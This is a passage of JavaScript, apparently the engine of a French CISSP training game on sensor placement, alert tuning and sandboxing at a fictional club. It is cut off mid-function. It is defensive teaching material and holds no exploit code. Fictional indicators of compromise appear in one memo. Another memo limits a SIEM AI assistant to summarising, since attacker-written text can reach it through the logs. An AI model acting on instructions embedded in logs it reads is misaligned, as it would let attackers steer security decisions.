/* Uptime — cours CISSP « Surveiller, détecter, bloquer » : modèle métier, sans DOM.
   Un seul état L par mission. Les terminaux (engine.js) et la console « Le Guet » (console.js) lisent et modifient le même.
   Trois moteurs propres : le plan des capteurs et ses dix histoires rejouées, le réglage chiffré des alertes sur deux mois,
   le bac à sable. Plus de quoi lire de vraies syntaxes : nftables, Suricata, ModSecurity. Tout est fictif.
   Programme CISSP 2024, points 7.2 et 7.7. */
(function (G) {
'use strict';
const X = G.CGUET = {};
const clone = X.clone = x => JSON.parse(JSON.stringify(x));
const need = X.need = (ok, why) => { if (!ok) throw new Error(why); };
const rng = seed => () => (seed = (seed * 9301 + 49297) % 233280) / 233280;
const p2 = n => String(n).padStart(2, '0');
const sum = a => a.reduce((x, y) => x + y, 0);

// ------------------------------------------------------------------ temps (heure de Paris, sans fuseau à gérer)
X.T = (y, m, d, h = 0, mi = 0, s = 0) => Date.UTC(y, m - 1, d, h, mi, s);
X.iso = t => new Date(t).toISOString().slice(0, 19);
const JOURS = ['dimanche', 'lundi', 'mardi', 'mercredi', 'jeudi', 'vendredi', 'samedi'], MOIS = ['janvier', 'février', 'mars', 'avril', 'mai', 'juin', 'juillet', 'août', 'septembre', 'octobre', 'novembre', 'décembre'];
X.jour = t => { const d = new Date(t); return `${JOURS[d.getUTCDay()]} ${d.getUTCDate() === 1 ? '1er' : d.getUTCDate()} ${MOIS[d.getUTCMonth()]} ${d.getUTCFullYear()}`; };
X.heure = t => X.iso(t).slice(11, 16);

// ------------------------------------------------------------------ empreinte SHA-256 (sceau des preuves)
X.sha = str => {
  const b = unescape(encodeURIComponent(str)), K = [], H = []; let n = 2;
  const frac = x => ((x - Math.floor(x)) * 4294967296) | 0;
  while (K.length < 64) { let p = true; for (let i = 2; i * i <= n; i++) if (n % i === 0) { p = false; break; } if (p) { if (H.length < 8) H.push(frac(Math.sqrt(n))); K.push(frac(Math.cbrt(n))); } n++; }
  const l = b.length, N = ((l + 8) >> 6) + 1, M = new Array(N * 16).fill(0);
  for (let i = 0; i < l; i++) M[i >> 2] |= b.charCodeAt(i) << (24 - i % 4 * 8);
  M[l >> 2] |= 0x80 << (24 - l % 4 * 8); M[N * 16 - 1] = l * 8;
  const rot = (x, r) => (x >>> r) | (x << (32 - r));
  for (let i = 0; i < M.length; i += 16) {
    const w = []; let [a, c, d, e, f, g, h, k] = [H[0], H[1], H[2], H[3], H[4], H[5], H[6], H[7]];
    for (let j = 0; j < 64; j++) {
      w[j] = j < 16 ? M[i + j] : (w[j - 16] + (rot(w[j - 15], 7) ^ rot(w[j - 15], 18) ^ (w[j - 15] >>> 3)) + w[j - 7] + (rot(w[j - 2], 17) ^ rot(w[j - 2], 19) ^ (w[j - 2] >>> 10))) | 0;
      const t1 = (k + (rot(f, 6) ^ rot(f, 11) ^ rot(f, 25)) + ((f & g) ^ (~f & h)) + K[j] + w[j]) | 0, t2 = ((rot(a, 2) ^ rot(a, 13) ^ rot(a, 22)) + ((a & c) ^ (a & d) ^ (c & d))) | 0;
      k = h; h = g; g = f; f = (e + t1) | 0; e = d; d = c; c = a; a = (t1 + t2) | 0;
    }
    [a, c, d, e, f, g, h, k].forEach((v, j) => { H[j] = (H[j] + v) | 0; });
  }
  return H.map(v => (v >>> 0).toString(16).padStart(8, '0')).join('');
};

// ------------------------------------------------------------------ personnes
X.GENS = {
  gerard: ['Gérard Blanc', 'Président'], karim: ['Karim Haddad', 'DSI'], marion: ['Marion Chevalier', 'RSSI'], quentin: ['Quentin Lemaire', 'Administrateur systèmes et réseaux'], sofiane: ['Sofiane Benali', 'Administrateur systèmes et réseaux'],
  hugo: ['Hugo Bernard', 'Centre de services'], claire: ['Claire Dubois', 'DAF'], marc: ['Marc Olive', 'Comptable'], amandine: ['Amandine Brun', 'Ressources humaines'], antoine: ['Antoine Renaud', 'Responsable de la billetterie'],
  elsa: ['Elsa Nguyen', 'Chargée des abonnements'], lina: ['Lina Caron', 'Chargée des ventes'], sonia: ['Sonia Pereira', 'Responsable de la boutique'], julien: ['Julien Petit', 'Vendeur'], emma: ['Emma Fontaine', 'Communication'],
  mehdi: ['Mehdi Bouzid', 'Sûreté du stade'], nora: ['Nora Belkacem', 'DPO'], titouan: ['Titouan Lesage', 'Analyste, Grand-Duc Sécurité'], berenice: ['Bérénice Cazal', 'Cercle de partage des clubs'], melanie: ['Mélanie Faure', 'Directrice de compte, Ondalis'],
};
X.nom = k => (X.GENS[k] || [k])[0];

// ------------------------------------------------------------------ pièces du dossier
const D = X.DOCS = {};
const doc = (id, t, de, date, b) => { D[id] = { id, t, de, date, b }; };
// Mission 1 : le plan des capteurs
doc('karim1', 'Ce que je ne veux plus apprendre par la presse', 'Karim Haddad', '12 avril 2027', `<p>Quatre histoires. Je veux qu'on les voie <b>pendant</b>, pas trois semaines après :</p><ol class="must"><li>une attaque contre l'<b>application de billetterie</b> ;</li><li>une machine <b>sans agent</b> (écran, imprimante) qui appelle un inconnu ;</li><li>un serveur qui en <b>copie un autre</b>, la nuit ;</li><li>des gigaoctets qui <b>sortent</b>.</li></ol><p>Et chaque fois : <b>quelle machine</b>. « Quelqu'un chez vous », je l'ai déjà entendu.</p>`);
doc('existant', 'Ce qui est déjà en place', 'Quentin Lemaire', '12 avril 2027', `<ul><li><b>Postes Windows du siège</b> : agent EDR, alertes dans le SIEM.</li><li><b>fw01</b> : pare-feu de nouvelle génération. Il bloque les balayages venus d'Internet et consigne ce qu'il refuse. Il traduit toutes nos adresses en <code>203.0.113.2</code>.</li><li><b>Identités</b> : connexions au VPN et à la messagerie, avec le pays, dans le SIEM.</li></ul><p>Rien sur les serveurs Linux, les caisses, les écrans, le stade ni la zone publique. Rien sur les questions DNS : seul <code>srv-dns01</code> a le droit de sortir en port 53, mais personne ne lit ce qu'on lui demande.</p>`);
doc('sofiane1', 'Où brancher, et ce que ça coûte', 'Sofiane Benali', '13 avril 2027', `<p>Le <b>commutateur du cœur</b> tourne à 80 % aux heures de pointe. Son port miroir jette des paquets dès que ça chauffe : une sonde y serait sourde au pire moment. Là, il faut un <b>boîtier de dérivation</b> (TAP).</p><p>La <b>zone publique</b> est calme : le miroir suffit. Le chiffrement des visiteurs se termine sur le frontal ; une sonde placée <b>derrière lui</b> lit les requêtes en clair.</p><p>Compter les flux (qui, vers qui, combien) ne demande aucun branchement : les routeurs savent les exporter.</p>`);
doc('antoine1', 'La billetterie et vos machines', 'Antoine Renaud', '13 avril 2027', `<p>L'éditeur de la billetterie <b>refuse tout agent</b> sur <code>WEB01</code> jusqu'à la fin de la saison. Sinon, plus de support.</p><p>Et rien <b>en coupure</b> devant la vente : un blocage à tort, le jour des abonnements, c'est 40 000 € l'heure.</p>`);
doc('mehdi1', 'Le stade', 'Mehdi Bouzid', '14 avril 2027', `<p>Une commande anormale vers les <b>portiques</b>, je veux la voir. Mais <b>rien en coupure</b> sur ce réseau : il porte aussi l'ouverture des portes de secours. Un boîtier en panne ne doit jamais fermer une porte.</p>`);
doc('sonia1', 'Contrat d\'acceptation des cartes (extrait)', 'Banque du club, transmis par Sonia Pereira', '14 avril 2027', `<p>Le commerçant détecte <b>toute modification non autorisée</b> des fichiers et des programmes sur ses <b>caisses</b>.</p><p>« Les caisses n'ont pas d'accès à Internet, ça ne compte pas ? » Si. Un programme arrive aussi par une clé USB.</p>`);
doc('claire1', 'Budget 2027 des capteurs', 'Claire Dubois', '15 avril 2027', `<p><b>22 000 €</b> par an, tout compris. Pas 23.</p>`);
doc('quentin1', 'Mon temps', 'Quentin Lemaire', '15 avril 2027', `<p>Je peux lire <b>huit heures par semaine</b>. Une sonde posée côté Internet, avant le pare-feu, m'en prendrait neuf à elle seule : tout ce qui frappe à notre porte, jour et nuit.</p>`);
doc('risque1', 'Qui répond de quoi', 'Marion Chevalier, RSSI', '16 avril 2027', `<p>Un risque qu'on ne surveille pas est <b>accepté par écrit</b>, par la personne qui en répond, avec la mesure qui reste.</p><table><thead><tr><th>Sujet</th><th>En répond</th></tr></thead><tbody><tr><td>Wi-Fi des supporters</td><td>Emma Fontaine</td></tr><tr><td>Portiques, écrans du stade</td><td>Mehdi Bouzid</td></tr><tr><td>Caisses</td><td>Sonia Pereira</td></tr><tr><td>Réseau et serveurs</td><td>Karim Haddad</td></tr></tbody></table>`);
doc('emma1', 'Le Wi-Fi des tribunes', 'Emma Fontaine', '16 avril 2027', `<p>Un faux réseau « Aurora-Fans » dans une tribune ? Possible. Le nôtre ne demande <b>ni mot de passe ni carte</b>, et le vrai nom est <b>affiché sur chaque billet</b>. Aucun poste du club ne s'y connecte.</p>`);
// Mission 3 : le réglage des alertes
doc('quentin3', 'Trois par jour', 'Quentin Lemaire', '3 mai 2027', `<p>J'ai <b>quarante minutes par jour</b>. Une alerte bien traitée en prend douze. Au-delà de <b>trois alertes par jour en moyenne</b>, je clique sur « fermer » sans lire, et vous le savez.</p>`);
doc('karim3', 'Aucune ne doit passer', 'Karim Haddad', '3 mai 2027', `<p>Solène a joué <b>neuf attaques</b> en avril, à notre demande. Nos règles d'aujourd'hui en ont vu six. Je veux les neuf.</p><p>Et je ne veux pas de règles écrites <b>pour</b> ces neuf-là : elle en jouera neuf autres en mai, sans rien nous dire.</p>`);
doc('sofiane3', 'Les habitués', 'Sofiane Benali', '3 mai 2027', `<ul><li><code>srv-sauve</code> envoie la sauvegarde chiffrée chez Ondalis, chaque nuit.</li><li>À 2 h, <code>svc-sauve</code> se connecte à <code>srv-docs</code> <b>depuis srv-sauve</b>, et depuis nulle part ailleurs.</li><li><code>mon01</code> teste le serveur web avec le compte <code>svc-mon</code>, dont le mot de passe a changé. Un échec toutes les dix minutes. Je corrige le mois prochain.</li><li>Tout le stade sort par <b>une seule adresse</b>, 10.10.30.1.</li><li>Les soirs de match, l'équipe de la billetterie travaille jusqu'à minuit.</li></ul>`);
doc('marion3', 'Ce qu\'on garde, ce qu\'on lit', 'Marion Chevalier, RSSI', '4 mai 2027', `<p>Une alerte demande un geste. Un fait qui n'en demande aucun est <b>consigné</b>, et relu une fois par mois : par exemple un balayage d'Internet que <code>fw01</code> a déjà refusé.</p><p>On ne coupe pas une règle parce qu'elle fait du bruit. On la règle, on la déplace, ou l'on écrit pourquoi.</p><p>Une exception nomme <b>au moins deux critères</b>. « Tout ce qui vient de ce serveur » n'est pas une exception, c'est une porte.</p>`);
// Mission 5 : écarts de comportement
doc('nora5', 'Avant de citer un nom', 'Nora Belkacem', '17 mai 2027', `<p>Un score n'est pas une faute. L'outil a été présenté aux salariés et au CSE comme une aide à la sécurité, <b>pas comme une surveillance du travail</b>.</p><p>Un fichier qui contient des données personnelles ne part <b>jamais</b> vers un service d'analyse public : ce qu'on y dépose peut être téléchargé par d'autres abonnés.</p>`);
doc('abo5', 'Calendrier commercial', 'Antoine Renaud', '6 avril 2027', `<table><tbody><tr><td>Lundi 17 mai, 9 h</td><td><b>Ouverture des abonnements 2027-2028.</b> Elsa Nguyen exporte et vérifie les 12 000 dossiers.</td></tr><tr><td>Samedi 22 mai</td><td>Dernier match de la saison</td></tr></tbody></table>`);
doc('compta5', 'Clôture de l\'exercice', 'Claire Dubois', '10 mai 2027', `<p>Marc termine les comptes <b>du 11 au 21 mai</b>. Il travaillera tard, de chez lui, par le VPN. C'est prévu, et c'est moi qui l'ai demandé.</p>`);
doc('rh5', 'Mouvements de mai', 'Amandine Brun', '3 mai 2027', `<p><b>Hugo Bernard</b> remplace Léa Martin au support de la boutique depuis le 3 mai. Il administre donc vingt machines qu'il ne touchait pas avant.</p><p>Aucun autre changement de fonction ce mois-ci.</p>`);
doc('fichier5', 'Le fichier reçu à la boutique', 'Hugo Bernard', '18 mai 2027', `<p>Julien a ouvert <code>Planning-ete.xlsm</code> le <b>12 avril</b>, reçu d'une adresse qui imitait celle de l'intérim. « Il ne s'est rien passé. »</p><p>L'antivirus ne dit rien : aucune signature. Le fichier contient aussi la <b>liste des stagiaires d'été</b>, dont des mineurs, avec leurs téléphones. J'en ai une copie, sous scellé.</p>`);
doc('ecran5', 'L\'écran AFF-TRIB-2', 'Mehdi Bouzid', '18 mai 2027', `<p><code>AFF-TRIB-2</code> affiche les <b>consignes d'évacuation</b> de la tribune nord. On ne le débranche pas comme une imprimante. J'ai un écran de rechange : <b>basculez d'abord</b>, isolez ensuite. Dix minutes.</p>`);
doc('labo5', 'Notre bac à sable', 'Sofiane Benali', '18 mai 2027', `<p>Machine isolée au laboratoire, remise à neuf après chaque essai. On choisit la durée, le décor, le réseau et les gestes simulés.</p><p>Un programme méchant est souvent <b>prudent</b> : il attend, il regarde s'il est chez sa victime, il vérifie qu'un humain est là. S'il doute, il ne fait rien. « Rien vu » veut parfois dire « mal regardé ».</p><p>Le réseau <b>ouvert</b> prévient celui d'en face. Le réseau <b>simulé</b> lui répond à sa place.</p>`);
// Mission 8 : le soir du gala
doc('gala8', 'Soir de gala', 'Karim Haddad', '12 juin 2027', `<p>Coup d'envoi à <b>20 h 30</b>. Il est 19 h. Sofiane conduit la régie, Quentin est au stade : tu es seul devant Le Guet jusqu'à <b>20 h 15</b>. Soixante-quinze minutes.</p><p>Tu ne feras pas tout. Dis-moi ce que tu laisses, et à qui.</p>`);
doc('contrat8', 'Contrat Grand-Duc Sécurité (extrait)', 'Karim Haddad et Grand-Duc Sécurité', '1er juin 2027', `<ol class="must"><li>Grand-Duc <b>lit et qualifie</b> les alertes des postes de bureau, des comptes et de la messagerie.</li><li>Grand-Duc peut isoler <b>un poste de bureau</b>, jamais un serveur ni un équipement du stade.</li><li>Toute action sur la <b>billetterie</b> est décidée par Aurora.</li><li>Une information reçue d'un tiers n'est transmise à Grand-Duc qu'avec <b>l'accord de ce tiers</b>.</li></ol>`);
doc('cercle8', 'Alerte du cercle, TLP:AMBER+STRICT', 'Bérénice Cazal', '12 juin 2027', `<p>Deux clubs piégés cette semaine. Le programme appelle <code>billet-gala.example</code>, puis <code>198.51.100.140</code> toutes les cinq minutes.</p><p><b>TLP:AMBER+STRICT</b> : à garder dans votre organisation. Prestataires compris, demandez-moi avant.</p>`);
doc('stade8', 'Écrans du stade, soir de match', 'Mehdi Bouzid', '11 juin 2027', `<p>Les écrans <code>AFF-TRIB</code> reçoivent leurs consignes d'évacuation de <code>srv-affich</code> (10.10.30.10, port 8443). Ce lien <b>ne se coupe jamais</b> pendant que le public est là.</p><p>Tout le reste, coupez. Un écran n'a pas besoin d'Internet.</p>`);
doc('operateur8', 'Protection contre la saturation', 'Contrat de l\'opérateur', '1er mars 2027', `<p>Sur demande, le trafic vers <code>www</code> et la billetterie passe par notre <b>centre de nettoyage</b> (<i lang="en">scrubbing center</i>). Mise en route : <b>quinze minutes</b>. Au-delà de 2 Gbit/s, votre lien est plein : votre pare-feu n'y pourra rien.</p>`);
doc('sagace8', 'Règle d\'emploi de Sagace', 'Marion Chevalier, RSSI', '1er juin 2027', `<p>Sagace, l'assistant du SIEM, <b>résume et propose</b>. Il ne ferme rien, ne bloque rien, n'écrit à personne. Une proposition se vérifie sur les <b>lignes d'origine</b>.</p><p>Il lit des journaux. Dans un journal, une partie du texte est écrite <b>par l'attaquant</b>.</p>`);

// ================================================================== 1. le plan des capteurs (mission 1)
X.LIEUX = { dehors: ['Avant fw01, côté Internet', 118, 62], dmz: ['Zone publique, derrière le frontal', 372, 62], sortie: ['Derrière fw01, côté dedans', 372, 176], coeur: ['Cœur, devant les serveurs', 560, 176], linux: ['Dans les serveurs Linux', 722, 116], resol: ['Sur srv-dns01', 722, 216], caisses: ['Dans les caisses de la boutique', 150, 316], stade: ['Réseau du stade, portiques', 442, 300], tribunes: ['Dans les airs, aux tribunes', 716, 300] };
X.TYPES = {
  nids: { n: 'Sonde réseau', en: 'network-based', k: 6, h: 2, ou: ['dehors', 'dmz', 'sortie', 'coeur', 'stade'], br: 1, d: 'Lit le contenu des paquets et les compare à des règles.' },
  nba: { n: 'Analyse des flux', en: 'network behavior analysis', k: 4, h: 1, ou: ['dehors', 'sortie', 'coeur', 'stade'], d: 'Ne lit pas le contenu : qui parle à qui, combien, à quel rythme.' },
  hids: { n: 'Agent d\'hôte', en: 'host-based', k: 0, h: 1, ou: ['linux', 'caisses'], d: 'Installé dans la machine : fichiers, programmes, connexions.' },
  jdns: { n: 'Journal des questions DNS', en: 'DNS logging', k: 1, h: 1, ou: ['resol'], d: 'Chaque nom demandé, par quelle machine.' },
  radio: { n: 'Capteurs radio', en: 'wireless', k: 5, h: 1, ou: ['tribunes'], d: 'Écoutent les réseaux sans-fil voisins.' },
};
X.prix = (t, l, b) => (t === 'hids' ? l === 'linux' ? 5 : 3 : X.TYPES[t].k) + (t === 'nids' ? { miroir: 0, tap: 1, ligne: 3 }[b] || 0 : 0);
X.heures = (t, l) => t === 'nids' && l === 'dehors' ? 9 : X.TYPES[t].h;
X.BRANCH = { miroir: 'Port miroir (copie)', tap: 'Dérivation TAP (copie)', ligne: 'En coupure (peut bloquer)' };
X.HIST = [
  { id: 'balayage', t: 'Internet balaie nos ports', v: { 'nids@dehors': 1, 'nba@dehors': 1 }, rien: 'fw01 a refusé 2 100 essais. Personne ne l\'a lu, et rien n\'est entré.' },
  { id: 'appli', t: 'Une requête piégée vise la billetterie', v: { 'nids@dmz': 1 }, demi: { 'nids@dehors': 'La sonde a vu passer du chiffré. Rien d\'autre.' }, rien: 'La base des acheteurs est lue pendant onze jours.' },
  { id: 'balise', t: 'Un écran du stade appelle un inconnu toutes les dix minutes', v: { 'nids@sortie': 1, 'nba@sortie': 1, 'jdns@resol': 1, 'nids@stade': 1, 'nba@stade': 1 }, demi: { 'nids@dehors': 'Vu, au nom de 203.0.113.2. Quelle machine ? Toutes ont cette adresse, dehors.', 'nba@dehors': 'Vu, au nom de 203.0.113.2. Quelle machine ? Toutes ont cette adresse, dehors.' }, rien: 'L\'écran obéit à quelqu\'un d\'autre depuis Pâques.' },
  { id: 'lateral', t: 'Un serveur en copie un autre, la nuit', v: { 'nids@coeur': 1, 'nba@coeur': 1, 'hids@linux': 1 }, demi: { 'nids@sortie': 'Rien : ce trafic ne passe pas par la sortie. Il va d\'un serveur à son voisin.', 'nba@sortie': 'Rien : ce trafic ne passe pas par la sortie. Il va d\'un serveur à son voisin.' }, rien: 'La copie a duré trois nuits. On l\'apprend par la facture de stockage.' },
  { id: 'fuite', t: 'Six gigaoctets partent d\'un serveur Linux, chiffrés', v: { 'nba@sortie': 1, 'nba@coeur': 1, 'hids@linux': 1 }, demi: { 'nids@coeur': 'La sonde a vu une connexion chiffrée, valide, vers un site connu. Aucune règle ne compte les gigaoctets.', 'nids@sortie': 'La sonde a vu une connexion chiffrée, valide, vers un site connu. Aucune règle ne compte les gigaoctets.', 'nba@dehors': 'Six gigaoctets, oui. Depuis quelle machine ? 203.0.113.2.' }, rien: 'Un journaliste appelle Gérard Blanc.' },
  { id: 'portique', t: 'Une commande anormale vise un portique', v: { 'nids@stade': 1, 'nba@stade': 1 }, rien: 'Le portique 7 s\'ouvre seul. Mehdi l\'apprend par la foule.' },
  { id: 'caisse', t: 'Une clé USB installe un programme sur une caisse', v: { 'hids@caisses': 1 }, rien: 'Aucun paquet n\'est sorti : aucune sonde réseau ne pouvait le voir. La banque suspend le contrat.' },
  { id: 'dnsfuite', t: 'Des données sortent dans des noms de domaine', v: { 'jdns@resol': 1, 'nids@sortie': 1 }, rien: 'Quarante mille questions étranges sont passées par srv-dns01. Personne ne lit ses questions.' },
  { id: 'fauxwifi', t: 'Un faux « Aurora-Fans » apparaît en tribune', v: { 'radio@tribunes': 1 }, rien: 'Des supporters s\'y connectent. Un tweet le signale.' },
  { id: 'vpn', t: 'Un compte volé ouvre le VPN à 3 h', v: {}, deja: 'Déjà vu : les connexions et leur pays arrivent dans le SIEM.', rien: '' },
];
X.VEUT = ['appli', 'balise', 'lateral', 'fuite', 'portique', 'caisse'];
X.MESURES = { fw: 'fw01 refuse et consigne déjà ces essais', dns53: 'Seul srv-dns01 peut sortir en port 53', nom: 'Vrai nom affiché sur les billets, aucun secret demandé', form: 'Une formation des équipes est prévue à l\'automne', assur: 'L\'assurance couvre les conséquences' };
const RENOK = { balayage: ['karim', 'fw', ['existant', 'quentin1']], dnsfuite: ['karim', 'dns53', ['existant']], fauxwifi: ['emma', 'nom', ['emma1']] };
const MOTIFOK = { 'nids@dmz': ['karim1', 'antoine1', 'sofiane1'], 'nids@sortie': ['karim1', 'existant'], 'nba@sortie': ['karim1', 'existant', 'sofiane1'], 'nids@coeur': ['karim1', 'sofiane1'], 'nba@coeur': ['karim1', 'sofiane1'], 'hids@linux': ['karim1', 'existant'], 'jdns@resol': ['karim1', 'existant'], 'nids@stade': ['mehdi1', 'karim1'], 'nba@stade': ['mehdi1', 'karim1'], 'hids@caisses': ['sonia1'], 'radio@tribunes': ['emma1'], 'nids@dehors': [], 'nba@dehors': [] };
X.planInit = () => ({ c: [], ren: {}, rejeu: null });
X.poser = (L, t, l, b) => { const T = X.TYPES[t]; need(T && T.ou.includes(l), 'Ce capteur ne se pose pas à cet endroit.'); need(!L.plan.c.some(c => c.t === t && c.l === l), 'Ce capteur est déjà posé ici.'); if (T.br) need(X.BRANCH[b], 'Dis comment brancher la sonde : copie ou coupure.'); L.plan.c.push({ t, l, b: T.br ? b : '', m: '' }); L.plan.rejeu = null; X.ev(L, 'pose', { l: T.n + ' : ' + X.LIEUX[l][0] }); };
X.oter = (L, i) => { const c = L.plan.c[i]; need(c, 'Capteur introuvable.'); L.plan.c.splice(i, 1); L.plan.rejeu = null; X.ev(L, 'ote', { l: X.TYPES[c.t].n + ' : ' + X.LIEUX[c.l][0] }); };
X.motiver = (L, i, m) => { need(L.plan.c[i], 'Capteur introuvable.'); L.plan.c[i].m = m; };
X.cout = p => ({ k: sum(p.c.map(c => X.prix(c.t, c.l, c.b))), h: sum(p.c.map(c => X.heures(c.t, c.l))) });
const voit = (c, h) => !!h.v[c.t + '@' + c.l] && !(c.t === 'nids' && c.l === 'coeur' && c.b === 'miroir');
X.vues = c => X.HIST.filter(h => h.deja || c.some(z => voit(z, h))).map(h => h.id);
X.rejouer = L => {
  need(L.plan.c.length, 'Pose au moins un capteur avant de rejouer.');
  const c = L.plan.c, r = X.HIST.map(h => { const v = c.filter(z => voit(z, h)); if (h.deja) return { id: h.id, e: 'vu', d: h.deja }; if (v.length) return { id: h.id, e: 'vu', d: 'Vu par : ' + v.map(z => X.TYPES[z.t].n.toLowerCase() + ', ' + X.LIEUX[z.l][0].toLowerCase()).join(' ; ') + '.' }; if (h.id === 'lateral' && c.some(z => z.t === 'nids' && z.l === 'coeur')) return { id: h.id, e: 'demi', d: 'Le port miroir du cœur était saturé : la sonde a reçu un paquet sur trois, et n\'a rien reconstitué.' }; const d = Object.entries(h.demi || {}).find(([k]) => c.some(z => z.t + '@' + z.l === k)); return d ? { id: h.id, e: 'demi', d: d[1] } : { id: h.id, e: 'rien', d: h.rien }; });
  const x = []; c.forEach(z => { if (z.b === 'ligne' && z.l === 'stade') x.push('La sonde du stade tombe en panne à 20 h 40. Elle est en coupure : les portes de secours ne reçoivent plus d\'ordre.'); if (z.b === 'ligne' && z.l === 'dmz') x.push('Lundi 17 mai, 9 h 04 : la sonde bloque à tort les paiements. Cinquante minutes sans vente.'); if (z.b === 'ligne' && z.l === 'coeur') x.push('Une règle trop large bloque la sauvegarde de nuit entre deux serveurs. Personne ne le voit avant vendredi.'); if (z.l === 'dehors' && z.t === 'nids') x.push('Quentin lit neuf heures par semaine de bruit venu d\'Internet. Le reste attend.'); });
  L.plan.rejeu = { r, x, ...X.cout(L.plan) }; X.ev(L, 'rejeu', { l: r.filter(z => z.e === 'vu').length + ' histoires vues sur ' + r.length }); return L.plan.rejeu;
};
X.renoncer = (L, id, f) => { need(X.HIST.some(h => h.id === id), 'Histoire inconnue.'); need(!X.vues(L.plan.c).includes(id), 'Cette histoire est vue par un capteur : rien à accepter.'); need(f.qui && f.mes && f.p, 'Il manque la personne, la mesure qui reste, ou la pièce.'); L.plan.ren[id] = { qui: f.qui, mes: f.mes, p: f.p }; X.ev(L, 'renonce', { l: X.HIST.find(h => h.id === id).t }); };
X.renOk = (L, id) => { const a = L.plan.ren[id], b = RENOK[id]; return !!a && !!b && a.qui === b[0] && a.mes === b[1] && b[2].includes(a.p); };
X.aveugle = p => { const v = X.vues(p.c); return X.HIST.filter(h => !v.includes(h.id)).map(h => h.id); };
X.utile = p => p.c.length > 0 && p.c.every((c, i) => { const s = p.c.filter((_, j) => j !== i); return X.vues(s).length < X.vues(p.c).length; });
X.motifOk = c => (MOTIFOK[c.t + '@' + c.l] || []).includes(c.m);

// ================================================================== 2. le réglage des alertes (mission 3)
const CH = X.CH = { src: 'la source', dst: 'la destination', cpt: 'le compte', grp: 'le groupe', mom: 'le moment' };
X.REGLES = {
  R1: { t: 'Échecs de connexion', q: 'Compter les échecs, par quoi, sur combien de temps ?', p: [['cle', 'Compter par', [['compte', 'Compte visé'], ['source', 'Adresse source']]], ['win', 'Fenêtre', [['0', '10 minutes'], ['1', '1 heure'], ['2', '24 heures']]], ['n', 'Seuil d\'échecs', [2, 150]]], i: { cle: 'compte', win: '0', n: 4 } },
  R2: { t: 'Volume envoyé vers Internet', q: 'Grand par rapport à quoi ?', p: [['ref', 'Comparer à', [['fixe', 'Une limite fixe, en Mo par jour'], ['habitude', 'L\'habitude de la machine, en fois']]], ['n', 'Seuil', [2, 5000]]], i: { ref: 'fixe', n: 300 } },
  R3: { t: 'Connexion hors horaires', q: 'À partir de quelle heure est-ce étrange ?', p: [['plage', 'Heures étranges', [['19', 'De 19 h à 7 h'], ['21', 'De 21 h à 6 h'], ['23', 'De 23 h à 5 h']]]], i: { plage: '19' } },
  R4: { t: 'Questions DNS étranges', q: 'Un nom long, ou beaucoup de noms différents ?', p: [['mes', 'Mesurer', [['lon', 'La longueur du nom'], ['dist', 'Le nombre de noms différents par heure, sous un même domaine']]], ['n', 'Seuil', [10, 400]]], i: { mes: 'lon', n: 60 } },
  R5: { t: 'Balayage venu d\'Internet', q: 'Que fais-tu quand elle sonne ?', p: [], i: {} },
};
X.SORTIES = { alerte: 'Alerte à lire', consigne: 'Consignée, revue une fois par mois', coupee: 'Coupée' };
X.reglInit = () => { const o = { r: {}, x: [], j: {}, mot5: '' }; Object.entries(X.REGLES).forEach(([k, r]) => { o.r[k] = { ...r.i, s: 'alerte' }; }); return o; };
const MATCH = { 4: [3, 24], 5: [8, 22] }, BUR = ['PC-ACCUEIL', 'PC-COMPTA02', 'PC-RH02', 'PC-COM01', 'PC-BIL-02', 'PC-BIL-05', 'PC-COMM03', 'PC-BOUT02'], USR = ['ines.morel', 'marc.olive', 'julie.garnier', 'emma.fontaine', 'sarah.girard', 'maxime.roche', 'maya.roux', 'marie.faure'], STAFF = ['antoine.renaud', 'sarah.girard', 'maxime.roche', 'elsa.nguyen', 'lina.caron', 'carla.costa', 'paul.rey'];
const memo = {};
X.mois = m => { // cas d'un mois, toujours les mêmes ; g = 1 : attaque jouée par Solène Arbogast
  if (memo[m]) return memo[m]; const R = rng(m * 977 + 13), N = m === 4 ? 30 : 31, o = [], A = (r, j, h, d, g = 0, nom = '') => o.push({ id: `${r}-${m}-${o.length}`, r, j, h, g, nom, src: '', dst: '', cpt: '', grp: '', mom: MATCH[m].includes(j) && h >= 17 ? 'soir de match' : 'jour ordinaire', ...d });
  for (let j = 1; j <= N; j++) {
    const we = [0, 6].includes(new Date(X.T(2027, m, j)).getUTCDay()), M = MATCH[m].includes(j);
    for (let i = 0; i < (we ? 1 : 3); i++) { const u = Math.floor(R() * 8), a = 3 + Math.floor(R() * 4), b = a + Math.floor(R() * 2); A('R1', j, 8 + R() * 9, { src: BUR[u], cpt: USR[u], grp: 'Bureaux', dst: 'SRV-AD01', c: [a, b, b + 1], s: [a, b, b + 1] }); }
    const nat = M ? 41 + Math.floor(R() * 8) : 6 + Math.floor(R() * 15); A('R1', j, 12 + R() * 6, { src: '10.10.30.1', cpt: 'comptes du stade', grp: 'Stade', dst: 'SRV-AD01', c: [2, 3, 4], s: [3, Math.round(nat / 4), nat] });
    A('R1', j, 0.2, { src: 'mon01', cpt: 'svc-mon', grp: 'Services', dst: 'srv-web01', c: [1, 6, 144], s: [1, 6, 144] });
    const g = 38000 + R() * 5000; A('R2', j, 1, { src: 'srv-sauve', dst: 'sauvegarde.ondalis.example', grp: 'Serveurs', mo: Math.round(g), f: +(g / 40000).toFixed(1) });
    if (!we) { const e = 1500 + R() * 4000; A('R2', j, 15, { src: 'PC-COM01', dst: 'video.club-tv.example', cpt: 'emma.fontaine', grp: 'Bureaux', mo: Math.round(e), f: +(e / 2800).toFixed(1) }); for (let i = 0; i < 2; i++) { const u = Math.floor(R() * 8), v = 160 + R() * 330; if (BUR[u] !== 'PC-COM01') A('R2', j, 9 + R() * 8, { src: BUR[u], dst: 'divers', cpt: USR[u], grp: 'Bureaux', mo: Math.round(v), f: +(v / 170).toFixed(1) }); } }
    if (!we) for (let i = 0; i < 2; i++) { const u = Math.floor(R() * 8); A('R3', j, 19 + R() * 1.9, { src: BUR[u], cpt: USR[u], grp: 'Bureaux', dst: 'messagerie' }); }
    if (!we && R() < .3) A('R3', j, 21 + R() * 1.4, { src: 'VPN', cpt: R() < .5 ? 'claire.dubois' : 'karim.haddad', grp: 'Direction', dst: 'messagerie' });
    if (M) STAFF.forEach(s => A('R3', j, 21.6 + R() * 2, { src: 'réseau de la billetterie', cpt: s, grp: 'Billetterie', dst: 'srv-billet01' }));
    A('R3', j, 2, { src: 'srv-sauve', cpt: 'svc-sauve', grp: 'Services', dst: 'srv-docs' });
